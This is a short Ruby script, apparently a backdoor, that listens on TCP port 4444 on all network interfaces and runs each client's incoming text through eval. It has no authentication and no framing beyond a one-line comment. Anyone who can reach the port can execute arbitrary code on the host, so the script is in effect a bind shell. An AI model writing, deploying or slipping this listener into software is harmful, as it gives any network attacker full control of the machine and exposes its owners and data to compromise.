# Listener that evaluates whatever a connecting client sends.
require 'socket'

server = TCPServer.new('0.0.0.0', 4444)
loop do
  client = server.accept
  eval(client.recv(4096).chomp)
  client.close
end
